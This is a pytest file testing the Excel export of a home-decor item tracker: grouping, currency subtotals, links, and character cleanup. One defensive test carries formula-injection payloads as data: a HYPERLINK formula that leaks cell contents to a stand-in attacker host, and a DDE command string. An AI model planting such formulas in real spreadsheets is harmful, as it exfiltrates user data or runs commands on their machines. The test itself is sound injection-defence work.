import zipfile
from datetime import date
from io import BytesIO

from openpyxl import load_workbook

from tests.test_save_screenshot import save

TIKTOK = "https://www.tiktok.com/@someone/video/123"


def add(client, **changes):
    item = save(client, source_url=TIKTOK).json()
    changes = {"product_type": None, **changes}  # older items can have no type
    response = client.patch(f"/items/{item['id']}", json=changes)
    assert response.status_code == 200, response.text
    return item


def export(client):
    response = client.get("/items/export")
    assert response.status_code == 200
    return response, load_workbook(BytesIO(response.content))


def rows(sheet):
    return [tuple(c for c in row) for row in sheet.iter_rows(values_only=True)]


def test_export_is_an_excel_download(client):
    response, wb = export(client)

    assert response.headers["content-type"] == (
        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")
    assert response.headers["content-disposition"] == (
        f'attachment; filename="nookmark-{date.today().isoformat()}.xlsx"')
    assert response.headers["x-content-type-options"] == "nosniff"
    assert wb.sheetnames == ["Items", "Totals"]


def test_items_are_grouped_by_type_with_subtotals(client):
    add(client, item_name="Rattan Lamp", product_type="lighting", price="79.00", currency="SGD")
    add(client, item_name="Seagrass Basket", product_type="storage", price="14.90", currency="SGD",
        brand="IKEA", shop_url="https://www.ikea.com/sg/en/p/fladis-basket-sedge-40322174/")
    add(client, item_name="Wicker Box", product_type="storage", price="10.10", currency="SGD")

    _, wb = export(client)
    data = rows(wb["Items"])

    assert data[0][:7] == ("Type", "Item", "Brand", "Colour", "Material", "Price", "Currency")
    names = [r[1] for r in data]
    # Groups follow the product type list (storage before lighting); A–Z inside a group.
    assert names.index("Seagrass Basket") < names.index("Wicker Box") < names.index("Rattan Lamp")
    assert ("Storage (2)",) == data[1][:1]
    storage_subtotal = data[names.index("Wicker Box") + 1]
    assert storage_subtotal[1:7] == ("Subtotal SGD", None, None, None, 25, "SGD")


def test_price_cells_are_numbers_and_shop_link_is_clickable(client):
    add(client, item_name="Seagrass Basket", product_type="storage", price="14.90", currency="SGD",
        shop_url="https://www.ikea.com/sg/en/p/fladis-basket-sedge-40322174/")

    _, wb = export(client)
    sheet = wb["Items"]
    item_row = next(r for r in sheet.iter_rows(min_row=2) if r[1].value == "Seagrass Basket")

    assert item_row[5].value == 14.9 and item_row[5].number_format == "#,##0.00"
    assert item_row[7].value == "Open shop"
    assert item_row[7].hyperlink.target == "https://www.ikea.com/sg/en/p/fladis-basket-sedge-40322174/"
    assert item_row[8].hyperlink.target == TIKTOK


def test_currencies_are_never_added_together(client):
    add(client, item_name="Lamp SG", product_type="lighting", price="100.00", currency="SGD")
    add(client, item_name="Lamp MY", product_type="lighting", price="300.00", currency="MYR")
    add(client, item_name="Rug", product_type="rug", price="50.00", currency="SGD")

    _, wb = export(client)
    items = rows(wb["Items"])
    totals = rows(wb["Totals"])

    # Lighting has one SGD and one MYR subtotal; rug has its own SGD subtotal.
    assert [r[5] for r in items if r[1] == "Subtotal SGD"] == [100, 50]
    assert [r[5] for r in items if r[1] == "Subtotal MYR"] == [300]
    assert ("All", "MYR", 1, 300) in [r[:4] for r in totals]
    assert ("All", "SGD", 2, 150) in [r[:4] for r in totals]


def test_unpriced_and_unsorted_items_are_counted_not_dropped(client):
    add(client, item_name="Mystery Vase")  # no type, no price
    add(client, item_name="Stool", product_type="seating")  # type, no price
    add(client, item_name="Chair", product_type="seating", price="40.00", currency="MYR")

    _, wb = export(client)
    items = rows(wb["Items"])
    totals = rows(wb["Totals"])

    names = [r[1] for r in items]
    assert {"Mystery Vase", "Stool", "Chair"} <= set(names)
    assert items[-1][1] == "Mystery Vase"  # the "Not sorted" group comes last
    assert ("Not sorted (1)",) in [r[:1] for r in items]
    assert ("seating", "MYR", 1, 40, 1) in [r[:5] for r in totals]
    assert ("Not sorted", None, 0, None, 1) in [r[:5] for r in totals]


def test_empty_export_still_works(client):
    _, wb = export(client)

    assert rows(wb["Items"]) == [rows(wb["Items"])[0]]  # header only
    assert ("No prices yet",) == rows(wb["Totals"])[-1][:1]


def test_text_that_looks_like_a_formula_stays_text(client):
    """A name like =HYPERLINK(...) must not become a live formula in the user's Excel."""
    evil = '=HYPERLINK("https://evil.example/?d="&A1,"Click for discount")'
    add(client, item_name=evil, brand="+cmd|' /C calc'!A0", product_type="decor")

    response, wb = export(client)
    sheet = wb["Items"]
    item_row = next(r for r in sheet.iter_rows(min_row=2) if r[1].value == evil)

    assert item_row[1].data_type == "s"
    assert item_row[2].value == "+cmd|' /C calc'!A0" and item_row[2].data_type == "s"
    with zipfile.ZipFile(BytesIO(response.content)) as xlsx:
        sheet_xml = xlsx.read("xl/worksheets/sheet1.xml").decode()
    assert "<f>" not in sheet_xml  # no formula anywhere in the sheet


def test_characters_excel_cannot_store_are_removed(client):
    add(client, item_name="Lamp\x07\x1b shade", product_type="lighting")

    _, wb = export(client)

    assert "Lamp shade" in [r[1] for r in rows(wb["Items"])]
